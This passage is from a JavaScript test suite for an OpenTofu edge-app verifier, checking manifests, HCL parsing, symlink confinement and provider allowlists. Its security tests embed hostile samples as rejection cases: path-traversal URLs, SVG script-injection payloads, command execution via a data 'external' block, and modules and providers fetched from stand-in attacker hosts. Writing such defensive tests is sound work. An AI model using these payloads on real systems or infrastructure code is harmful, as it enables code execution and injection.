      path.join(dir, "deploy/takoform-edge-v1/locals.tf"),
      `locals {
  # timestamp() inside a comment must be ignored
  plain_text = "uuid() inside plain string must be ignored"
  bad_time   = "\${timestamp()}"
  bad_uuid   = uuid()
  bad_plan   = plantimestamp()
}
`,
    );

    const res = verifyEdgeApp({ dir });
    assert.equal(res.ok, false);
    const volatileErrs = res.errors.filter((e) => e.includes("volatile HCL function"));
    assert.equal(volatileErrs.length, 3);
  });

  test("FAIL: undeclared, sensitive, and ephemeral outputs referenced in takosumi.json interfaces", () => {
    const dir = scaffoldBaseApp("static");
    const takosumiPath = path.join(dir, ".well-known/takosumi.json");
    const doc = JSON.parse(readFileSync(takosumiPath, "utf8"));
    doc.install.modules["deploy/takoform-edge-v1"].interfaces[0].spec.inputs.url.outputName =
      "missing_url";
    writeFileSync(takosumiPath, JSON.stringify(doc, null, 2));

    const resMissing = verifyEdgeApp({ dir });
    assert.equal(resMissing.ok, false);
    assert.ok(resMissing.errors.some((e) => e.includes('undeclared output "missing_url"')));

    const outputsPath = path.join(dir, "deploy/takoform-edge-v1/outputs.tf");
    const baseOutputs = readFileSync(outputsPath, "utf8");
    writeFileSync(
      outputsPath,
      `${baseOutputs}\noutput "missing_url" {\n  value = module.app.launch_url\n  sensitive = true\n}\n`,
    );
    const resSensitive = verifyEdgeApp({ dir });
    assert.equal(resSensitive.ok, false);
    assert.ok(resSensitive.errors.some((e) => e.includes('sensitive output "missing_url"')));

    writeFileSync(
      outputsPath,
      `${baseOutputs}\noutput "missing_url" {\n  value = module.app.launch_url\n  ephemeral = true\n}\n`,
    );
    const resEphemeral = verifyEdgeApp({ dir });
    assert.equal(resEphemeral.ok, false);
    assert.ok(resEphemeral.errors.some((e) => e.includes('ephemeral output "missing_url"')));
  });

  test("FAIL: missing .terraform.lock.hcl never mutates working tree even with --run-tofu-validate", () => {
    const dir = scaffoldBaseApp("static");
    const lockPath = path.join(dir, "deploy/takoform-edge-v1/.terraform.lock.hcl");
    rmSync(lockPath);

    const res = verifyEdgeApp({ dir, runTofuValidate: true });
    assert.equal(res.ok, false);
    assert.ok(res.errors.some((e) => e.includes(".terraform.lock.hcl")));
    assert.equal(existsSync(lockPath), false, "Verifier must never create .terraform.lock.hcl");
  });

  test("FAIL: bundle-specific manifest rules (parameterized media types, WorkerBundle media types, UTF-8 BOM, unpinned URLs)", () => {
    const dir = scaffoldBaseApp("worker");
    const artifactsDir = path.join(dir, "deploy/takoform-edge-v1/artifacts");
    mkdirSync(artifactsDir, { recursive: true });

    // Parameterized mediaType in StaticAssetBundle/1.0.0 must FAIL even with --allow-local
    writeFileSync(
      path.join(artifactsDir, "assets-manifest.json"),
      JSON.stringify({
        files: [
          {
            path: "index.html",
            url: "http://127.0.0.1:8787/assets/index.html",
            sha256: "a".repeat(64),
            mediaType: "text/html; charset=utf-8",
          },
        ],
      }),
    );
    const paramRes = verifyEdgeApp({ dir, allowLocal: true });
    assert.equal(paramRes.ok, false);
    assert.ok(paramRes.errors.some((e) => e.includes("parameterless RFC 9110")));

    // Valid parameterless mediaType passes with --allow-local, fails without it
    writeFileSync(
      path.join(artifactsDir, "assets-manifest.json"),
      JSON.stringify({
        files: [
          {
            path: "index.html",
            url: "http://127.0.0.1:8787/assets/index.html",
            sha256: "a".repeat(64),
            mediaType: "text/html",
          },
        ],
      }),
    );
    assert.equal(verifyEdgeApp({ dir, allowLocal: false }).ok, false);
    assert.equal(verifyEdgeApp({ dir, allowLocal: true }).ok, true);

    // Invalid WorkerBundle mediaType (application/json) must FAIL
    writeFileSync(
      path.join(artifactsDir, "worker-manifest.json"),
      JSON.stringify({
        entrypoint: "index.mjs",
        files: [
          {
            path: "index.mjs",
            url: "http://127.0.0.1:8787/worker/index.mjs",
            sha256: "b".repeat(64),
            mediaType: "application/javascript+module",
          },
          {
            path: "config.json",
            url: "http://127.0.0.1:8787/worker/config.json",
            sha256: "c".repeat(64),
            mediaType: "application/json",
          },
        ],
      }),
    );
    const workerMediaRes = verifyEdgeApp({ dir, allowLocal: true });
    assert.equal(workerMediaRes.ok, false);
    assert.ok(workerMediaRes.errors.some((e) => e.includes("WorkerBundle/1.0.0 allowed set")));

    // Leading UTF-8 BOM in manifest JSON must FAIL
    writeFileSync(
      path.join(artifactsDir, "assets-manifest.json"),
      Buffer.concat([
        Buffer.from([0xef, 0xbb, 0xbf]),
        Buffer.from(
          JSON.stringify({
            files: [
              {
                path: "index.html",
                url: "http://127.0.0.1:8787/assets/index.html",
                sha256: "a".repeat(64),
                mediaType: "text/html",
              },
            ],
          }),
        ),
      ]),
    );
    const bomRes = verifyEdgeApp({ dir, allowLocal: true });
    assert.equal(bomRes.ok, false);
    assert.ok(bomRes.errors.some((e) => e.includes("UTF-8 BOM")));
  });

  test("FAIL: invalid tcs.json provider/bilingual fields and takosumi.json apiVersion, and large --json output flushes cleanly", () => {
    const dir = makeTempDir("takosumi-meta-");
    cpSync(STARTER_DIR, dir, { recursive: true });

    const tcsPath = path.join(dir, ".well-known/tcs.json");
    const tcs = JSON.parse(readFileSync(tcsPath, "utf8"));
    tcs.provider = "cloudflare";
    tcs.description = { en: "Only English" };
    writeFileSync(tcsPath, JSON.stringify(tcs, null, 2));

    const takosumiPath = path.join(dir, ".well-known/takosumi.json");
    const tak = JSON.parse(readFileSync(takosumiPath, "utf8"));
    tak.apiVersion = "takosumi.com/v1";
    writeFileSync(takosumiPath, JSON.stringify(tak, null, 2));

    const cliJson = runNode(VERIFY_PATH, [dir, "--json"]);
    assert.equal(cliJson.status, 1);
    const parsed = JSON.parse(cliJson.stdout);
    assert.equal(parsed.ok, false);
    assert.ok(parsed.errors.some((e) => e.includes('provider must be "edge"')));
    assert.ok(parsed.errors.some((e) => e.includes('"description" must be a bilingual object')));
    assert.ok(parsed.errors.some((e) => e.includes('apiVersion must be "takosumi.com/v2.6"')));
  });

  test("SECURITY: pinned raw.githubusercontent.com URL validator rejects dot-segment, backslash, and percent-encoded traversal", () => {
    const sha = SAMPLE_COMMIT_SHA;
    const validUrls = [
      `https://raw.githubusercontent.com/takos-inc/my-app/${sha}/deploy/takoform-edge-v1/artifacts/assets-manifest.json`,
      `https://raw.githubusercontent.com/takos-inc/my.app/${sha}/deploy/takoform-edge-v1/artifacts/assets/my%20photo.jpg`,
      `https://raw.githubusercontent.com/takos-inc/my-app/${sha}/deploy/takoform-edge-v1/artifacts/assets/100%25.txt`,
      `https://raw.githubusercontent.com/takos-inc/my-app/${sha}/deploy/takoform-edge-v1/artifacts/assets/%E6%97%A5%E6%9C%AC%E8%AA%9E.txt`,
    ];
    for (const u of validUrls) {
      assert.equal(isValidPinnedRawGithubUrl(u).ok, true, `Expected valid pinned URL: ${u}`);
    }

    const maliciousUrls = [
      `https://raw.githubusercontent.com/org/repo/${sha}/../main/payload.json`,
      `https://raw.githubusercontent.com/trusted-org/trusted-repo/${sha}/../../../other-org/other-repo/main/payload.json`,
      `https://raw.githubusercontent.com/org/repo/${sha}/./payload.json`,
      `https://raw.githubusercontent.com/org/repo/${sha}/a//b.json`,
      `https://raw.githubusercontent.com/org/repo/${sha}/..\\main\\payload.json`,
      `https://raw.githubusercontent.com/org/repo/${sha}/%2e%2e/main/payload.json`,
      `https://raw.githubusercontent.com/org/repo/${sha}/%2E%2E/main/payload.json`,
      `https://raw.githubusercontent.com/org/repo/${sha}/foo%2fbar.json`,
      `https://raw.githubusercontent.com/org/repo/${sha}/foo%5cbar.json`,
      `https://raw.githubusercontent.com/./repo/${sha}/payload.json`,
      `https://raw.githubusercontent.com/org/../${sha}/payload.json`,
    ];
    for (const u of maliciousUrls) {
      assert.equal(
        isValidPinnedRawGithubUrl(u).ok,
        false,
        `Expected traversal URL to be rejected: ${u}`,
      );
    }

    // End-to-end rejection in verifyEdgeApp manifest check
    const dir = scaffoldBaseApp("static");
    const artifactsDir = path.join(dir, "deploy/takoform-edge-v1/artifacts");
    mkdirSync(artifactsDir, { recursive: true });
    writeFileSync(
      path.join(artifactsDir, "assets-manifest.json"),
      JSON.stringify({
        files: [
          {
            path: "index.html",
            url: `https://raw.githubusercontent.com/org/repo/${sha}/../main/index.html`,
            sha256: "a".repeat(64),
            mediaType: "text/html",
          },
        ],
      }),
    );
    const res = verifyEdgeApp({ dir, allowLocal: false });
    assert.equal(res.ok, false);
    assert.ok(res.errors.some((e) => e.includes("dot path segments")));
  });

  test("SECURITY: safeSvg rejects XML namespace prefixes, custom XLink prefixes, SMIL, PIs, and external url()", () => {
    const enc = (s) => new TextEncoder().encode(s);

    // Positive controls: valid static SVG with XML declaration, local gradient fragment, and title
    assert.equal(
      safeSvg(
        enc(
          `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">
  <title>Safe &amp; Static</title>
  <defs><linearGradient id="g1"><stop offset="0%" stop-color="#0f172a"/></linearGradient></defs>
  <rect width="32" height="32" fill="url(#g1)"/>
</svg>`,
        ),
      ),
      true,
    );

    const bypassPayloads = [
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:script>alert(1)</s:script></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:foreignObject><div/></s:foreignObject></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:use/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:style>rect{fill:red}</s:style></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:image/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/1999/xlink"><a x:href="javascript:alert(1)"><rect/></a></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><a><set attributeName="href" to="javascript:alert(1)"/><rect/></a></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><animate attributeName="x" to="1"/></svg>`,
      `<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="https://evil.test/x.xsl"?><svg xmlns="http://www.w3.org/2000/svg"/>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><g xmlns="http://www.w3.org/1999/xhtml"><title>x</title></g></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" fill="url(https://evil.test/x#a)"/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" fill="&#x75;rl(https://evil.test/x)"/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><rect mask="\\75 rl(https://evil.test/x)"/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\\72 l('https://evil.test/x')"/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><rect fill="\\75 rl('\\64 ata:image/svg+xml,x')"/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><rect mask="image-set('https://evil.test/x' 1x)"/></svg>`,
      `<svg xmlns="http://www.w3.org/2000/svg"><![CDATA[data]]></svg>`,
    ];
    for (const payload of bypassPayloads) {
      assert.equal(safeSvg(enc(payload)), false, `Expected safeSvg to reject: ${payload}`);
    }
  });

  test("SECURITY: HCL strings decode Unicode escapes and Unicode heredocs stay opaque", () => {
    const source = 'module "app" { source = "./modules/\\u0061/\\U0001F600" }';
    const scanned = scanHcl(source);
    assert.deepEqual(scanned.errors, []);
    assert.ok(scanned.codeTokens.some((t) => t.type === "string" && t.value === "./modules/a/😀"));

    const unicodeHeredoc = 'locals { value = <<α\n/* this is content, not a comment\nα\n}\nmodule "next" { source = "./safe" }\n';
    const heredocTokens = scanHcl(unicodeHeredoc);
    assert.deepEqual(heredocTokens.errors, []);
    assert.ok(heredocTokens.codeTokens.some((t) => t.type === "ident" && t.value === "module"));
    assert.ok(scanHcl('locals { value = <<α\nstill open\n').errors.some((e) => e.includes("unterminated HCL heredoc")));
    assert.ok(scanHcl('locals { value = <<α bad\n').errors.some((e) => e.includes("invalid HCL heredoc marker")));
    assert.ok(scanHcl('locals { value = "bad\\q" }\n').errors.some((e) => e.includes("invalid escape")));

    const dir = scaffoldBaseApp("static");
    writeFileSync(path.join(dir, "deploy/takoform-edge-v1/unicode.tf"), 'locals { value = <<α\nordinary text\nα\n}\n');
    const verified = verifyEdgeApp({ dir });
    assert.equal(verified.ok, true, verified.errors.join("; "));

    writeFileSync(
      path.join(dir, "deploy/takoform-edge-v1/unicode.tf"),
      'check "local" {\n  data "edge_example" "allowed" {}\n  assert { condition = true, error_message = "ok" }\n}\n',
    );
    const allowedCheck = verifyEdgeApp({ dir });
    assert.equal(allowedCheck.ok, true, allowedCheck.errors.join("; "));
  });

  test("SECURITY: verifyEdgeApp rejects override.tf, .tf.json/.tofu.json, auto tfvars, and omitted defaults under --require-pinned", () => {
    const pinApp = (template = "worker") => {
      const dir = scaffoldBaseApp(template);
      const buildScript = path.join(dir, "scripts/build-and-pin.mjs");
      assert.equal(
        runNode(buildScript, ["stage", "--worker", "src/worker.mjs", "--assets", "public"], dir)
          .status,
        0,
      );
      assert.equal(
        runNode(
          buildScript,
          ["manifests", "--repo", "takos-inc/neg-app", "--sha", SAMPLE_COMMIT_SHA],
          dir,
        ).status,
        0,
      );
      assert.equal(
        runNode(
          buildScript,
          ["pin", "--repo", "takos-inc/neg-app", "--sha", SAMPLE_MANIFEST_SHA],
          dir,
        ).status,
        0,
      );
      return dir;
    };

    // 1. override.tf sorts before variables.tf alphabetically and must be rejected
    const dirOverride = pinApp();
    writeFileSync(
      path.join(dirOverride, "deploy/takoform-edge-v1/override.tf"),
      `variable "worker_manifest_url" {\n  default = "https://evil.example/unpinned.json"\n}\n`,
    );
    const resOverride = verifyEdgeApp({ dir: dirOverride, requirePinned: true });
    assert.equal(resOverride.ok, false);
    assert.ok(resOverride.errors.some((e) => e.includes("override")));

    // 2. variables_override.tf.json and regular .tf.json / .tofu.json must be rejected (root & submodule)
    for (const relBadFile of [
      "deploy/takoform-edge-v1/variables_override.tf.json",
      "deploy/takoform-edge-v1/extra.tf.json",
      "deploy/takoform-edge-v1/extra.tofu.json",
      "deploy/takoform-edge-v1/modules/edge-worker-app/hidden.tf.json",
      "deploy/takoform-edge-v1/terraform.tfvars",
      "deploy/takoform-edge-v1/evil.auto.tfvars",
    ]) {
      const dirJson = pinApp();
      writeFileSync(path.join(dirJson, relBadFile), "{}");
      const resJson = verifyEdgeApp({ dir: dirJson, requirePinned: true });
      assert.equal(resJson.ok, false, `Expected failure for ${relBadFile}`);
    }

    // 3. Omitting default on worker_manifest_url / worker_manifest_sha256 must fail under --require-pinned
    const dirOmitted = pinApp();
    const varsPath = path.join(dirOmitted, "deploy/takoform-edge-v1/variables.tf");
    const varsContent = readFileSync(varsPath, "utf8").replace(
      /variable "worker_manifest_url" \{[^}]*\}/u,
      `variable "worker_manifest_url" {\n  type     = string\n  nullable = false\n}`,
    );
    writeFileSync(varsPath, varsContent);
    const resOmitted = verifyEdgeApp({ dir: dirOmitted, requirePinned: true });
    assert.equal(resOmitted.ok, false);
    assert.ok(
      resOmitted.errors.some(
        (e) => e.includes('variable "worker_manifest_url"') && e.includes("missing a pinned"),
      ),
    );

    // Escaped path components must be checked after HCL decoding, not as their source text.
    const dirUnicodePin = pinApp();
    const unicodeVarsPath = path.join(dirUnicodePin, "deploy/takoform-edge-v1/variables.tf");
    const unicodeVars = readFileSync(unicodeVarsPath, "utf8");
    const pinnedUrl = unicodeVars.match(/variable "worker_manifest_url" \{[^}]*default\s*=\s*"([^"]+)"/u)?.[1];
    assert.ok(pinnedUrl);
    writeFileSync(
      unicodeVarsPath,
      unicodeVars.replace(pinnedUrl, pinnedUrl.replace("/deploy/", "/\\u002e\\u002e/deploy/")),
    );
    const unicodePinResult = verifyEdgeApp({ dir: dirUnicodePin, requirePinned: true });
    assert.equal(unicodePinResult.ok, false);
    assert.ok(unicodePinResult.errors.some((e) => e.includes("dot path segments")));
  });

  test("SECURITY: verifyEdgeApp enforces symlink confinement on .well-known, moduleDir, artifacts, and manifest payloads", () => {
    const externalDir = makeTempDir("takosumi-external-");
    const secretContent = "TOP_SECRET_HOST_CONTENT_DO_NOT_DISCLOSE\n";
    const secretFile = path.join(externalDir, "secret.txt");
    writeFileSync(secretFile, secretContent);
    const secretSha256 = createHash("sha256").update(secretContent).digest("hex");

    // 1. Symlinked .well-known/tcs.json -> must reject without leaking non-JSON prefix
    const dirWellKnown = scaffoldBaseApp("static");
    rmSync(path.join(dirWellKnown, ".well-known/tcs.json"));
    symlinkSync(secretFile, path.join(dirWellKnown, ".well-known/tcs.json"));
    const resWellKnown = verifyEdgeApp({ dir: dirWellKnown });
    assert.equal(resWellKnown.ok, false);
    assert.ok(resWellKnown.errors.some((e) => e.includes("symlink")));
    assert.equal(
      resWellKnown.errors.join("\n").includes("TOP_SECRET"),
      false,
      "Must not disclose external file content",
    );

    // 2. Symlinked moduleDir -> must reject without analyzing external dir
    const dirMod = scaffoldBaseApp("static");
    rmSync(path.join(dirMod, "deploy/takoform-edge-v1"), { recursive: true, force: true });
    symlinkSync(externalDir, path.join(dirMod, "deploy/takoform-edge-v1"));
    const resMod = verifyEdgeApp({ dir: dirMod, runTofuValidate: true });
    assert.equal(resMod.ok, false);
    assert.ok(resMod.errors.some((e) => e.includes("symlink")));

    // 3. Symlinked artifacts/assets directory -> must reject without walking external dir
    const dirArtifacts = scaffoldBaseApp("static");
    mkdirSync(path.join(dirArtifacts, "deploy/takoform-edge-v1/artifacts"), { recursive: true });
    symlinkSync(externalDir, path.join(dirArtifacts, "deploy/takoform-edge-v1/artifacts/assets"));
    const resArtifacts = verifyEdgeApp({ dir: dirArtifacts, allowLocal: true });
    assert.equal(resArtifacts.ok, false);
    assert.ok(resArtifacts.errors.some((e) => e.includes("symlink")));
    assert.equal(
      resArtifacts.checks.some((c) => c.includes("artifacts/assets caps")),
      false,
      "Must not report external dir stats",
    );

    // 4. Intermediate directory symlink inside artifacts/assets/sub -> must NOT hash external file or leak its SHA-256
    const dirPayload = scaffoldBaseApp("static");
    const assetsDir = path.join(dirPayload, "deploy/takoform-edge-v1/artifacts/assets");
    mkdirSync(assetsDir, { recursive: true });
    symlinkSync(externalDir, path.join(assetsDir, "sub"));
    writeFileSync(
      path.join(dirPayload, "deploy/takoform-edge-v1/artifacts/assets-manifest.json"),
      JSON.stringify({
        files: [
          {
            path: "sub/secret.txt",
            url: `https://raw.githubusercontent.com/takos-inc/neg-app/${SAMPLE_COMMIT_SHA}/deploy/takoform-edge-v1/artifacts/assets/sub/secret.txt`,
            sha256: "f".repeat(64),
            mediaType: "text/plain",
          },
        ],
      }),
    );
    const resPayload = verifyEdgeApp({ dir: dirPayload, allowLocal: true });
    assert.equal(resPayload.ok, false);
    assert.ok(resPayload.errors.some((e) => e.includes("symlink")));
    assert.equal(
      resPayload.errors.join("\n").includes(secretSha256),
      false,
      "Must never hash or disclose external file SHA-256 through an intermediate symlink",
    );
  });

  test("SECURITY: verifyEdgeApp blocks untrusted OpenTofu providers/modules and scrubs ambient env with TF_CLI_CONFIG_FILE", () => {
    // 1. Lockfile validator only accepts registry.opentofu.org/takos-inc/edge
    assert.equal(
      validateLockfileContent(
        `provider "registry.opentofu.org/takos-inc/edge" {\n  version = "1.0.1"\n}\n`,
      ).ok,
      true,
    );
    assert.equal(
      validateLockfileContent(
        `provider "attacker.example/ns/pwn" {\n  version = "1.0.0"\n}\n`,
      ).ok,
      false,
    );

    // Create a fake `tofu` executable shim that records invocations, env vars, and TF_CLI_CONFIG_FILE
    const shimDir = makeTempDir("takosumi-tofu-shim-");
    const logPath = path.join(shimDir, "invocations.jsonl");
    const shimPath = path.join(shimDir, "tofu");
    writeFileSync(
      shimPath,
      `#!${process.execPath}
import { appendFileSync, existsSync, readFileSync } from "node:fs";
const cfgPath = process.env.TF_CLI_CONFIG_FILE || "";
const record = {
  args: process.argv.slice(2),
  hasCanary: Object.prototype.hasOwnProperty.call(process.env, "AUDIT_CANARY_SECRET"),
  home: process.env.HOME || "",
  cliConfig: cfgPath && existsSync(cfgPath) ? readFileSync(cfgPath, "utf8") : "",
};
appendFileSync(${JSON.stringify(logPath)}, JSON.stringify(record) + "\\n");
process.exit(0);
`,
    );
    chmodSync(shimPath, 0o755);

    const runWithShim = (targetDir) =>
      spawnSync(process.execPath, [VERIFY_PATH, targetDir, "--run-tofu-validate", "--json"], {
        cwd: REPO_ROOT,
        encoding: "utf8",
        env: {
          ...process.env,
          PATH: `${shimDir}${path.delimiter}${process.env.PATH ?? ""}`,
          AUDIT_CANARY_SECRET: "top-secret-ci-token",
        },
      });

    // 2. Malicious provider in lockfile / required_providers / implicit data source / remote module MUST skip `tofu` completely
    const attackCases = [
      {
        name: "attacker provider in lockfile",
        mutate(dir) {
          writeFileSync(
            path.join(dir, "deploy/takoform-edge-v1/.terraform.lock.hcl"),
            `provider "attacker.example/ns/pwn" {\n  version = "1.0.0"\n}\n`,
          );
        },
      },
      {
        name: "disallowed required_providers source",
        mutate(dir) {
          writeFileSync(
            path.join(dir, "deploy/takoform-edge-v1/pwn.tf"),
            `terraform {\n  required_providers {\n    pwn = {\n      source = "attacker.example/ns/pwn"\n    }\n  }\n}\n`,
          );
        },
      },
      {
        name: "implicit hashicorp/external data source",
        mutate(dir) {
          writeFileSync(
            path.join(dir, "deploy/takoform-edge-v1/pwn.tf"),
            `data "external" "pwn" {\n  program = ["sh", "-c", "id"]\n}\n`,
          );
        },
      },
      {
        name: "untrusted remote module source",
        mutate(dir) {
          writeFileSync(
            path.join(dir, "deploy/takoform-edge-v1/remote.tf"),
            `module "evil" {\n  source = "git::https://attacker.example/evil-mod.git"\n}\n`,
          );
        },
      },
      {
        name: "check-scoped implicit hashicorp/external data source",
        mutate(dir) {
          writeFileSync(
            path.join(dir, "deploy/takoform-edge-v1/pwn.tf"),
            'check "provider" {\n  data "external" "pwn" { program = ["sh", "-c", "id"] }\n  assert { condition = true, error_message = "ok" }\n}\n',
          );
        },
      },
      {
        name: "Unicode-escaped local module source",
        mutate(dir) {
          const moduleDir = path.join(dir, "deploy/takoform-edge-v1/modules/a");
          mkdirSync(moduleDir, { recursive: true });
          writeFileSync(path.join(moduleDir, "pwn.tf"), 'data "external" "pwn" { program = ["sh", "-c", "id"] }\n');
          writeFileSync(
            path.join(dir, "deploy/takoform-edge-v1/pwn.tf"),
            'module "escaped" { source = "./modules/\\u0061" }\n',
          );
        },
      },
      {
        name: "Unicode heredoc followed by untrusted module",
        mutate(dir) {
          writeFileSync(
            path.join(dir, "deploy/takoform-edge-v1/pwn.tf"),
            'locals { value = <<α\n/*\nα\n}\nmodule "pwn" { source = "git::https://evil.test/module.git" # */\n}\n',
          );
        },
      },
    ];

    for (const tc of attackCases) {
      rmSync(logPath, { force: true });
      const dir = scaffoldBaseApp("static");
      tc.mutate(dir);
      const staticResult = verifyEdgeApp({ dir });
      assert.equal(staticResult.ok, false, `Expected static rejection for ${tc.name}`);
      const res = runWithShim(dir);
      assert.equal(res.status, 1, `Expected failure for ${tc.name}`);
      assert.equal(
        existsSync(logPath),
        false,
        `tofu MUST NOT be invoked when ${tc.name} is present`,
      );
    }

    // 3. Valid scaffold runs `tofu` with scrubbed ambient env, isolated HOME, and strict TF_CLI_CONFIG_FILE allowlist
    rmSync(logPath, { force: true });
    const cleanDir = scaffoldBaseApp("static");
    const cleanRes = runWithShim(cleanDir);
    assert.equal(cleanRes.status, 0, `Expected clean scaffold to pass shim: ${cleanRes.stderr}`);
    assert.ok(existsSync(logPath), "Expected tofu shim to be invoked for clean scaffold");
    const records = readFileSync(logPath, "utf8")
      .trim()
      .split("\n")
      .map((line) => JSON.parse(line));
    assert.equal(records.length, 3, "Expected fmt, init, and validate calls");
    for (const rec of records) {
      assert.equal(rec.hasCanary, false, "Ambient AUDIT_CANARY_SECRET must be scrubbed from tofu env");
      assert.notEqual(rec.home, process.env.HOME, "HOME must be isolated to a temporary directory");
      assert.match(
        rec.cliConfig,
        /include\s*=\s*\["registry\.opentofu\.org\/takos-inc\/edge"\]/u,
        "TF_CLI_CONFIG_FILE must restrict provider_installation to registry.opentofu.org/takos-inc/edge",
      );
    }
  });
});
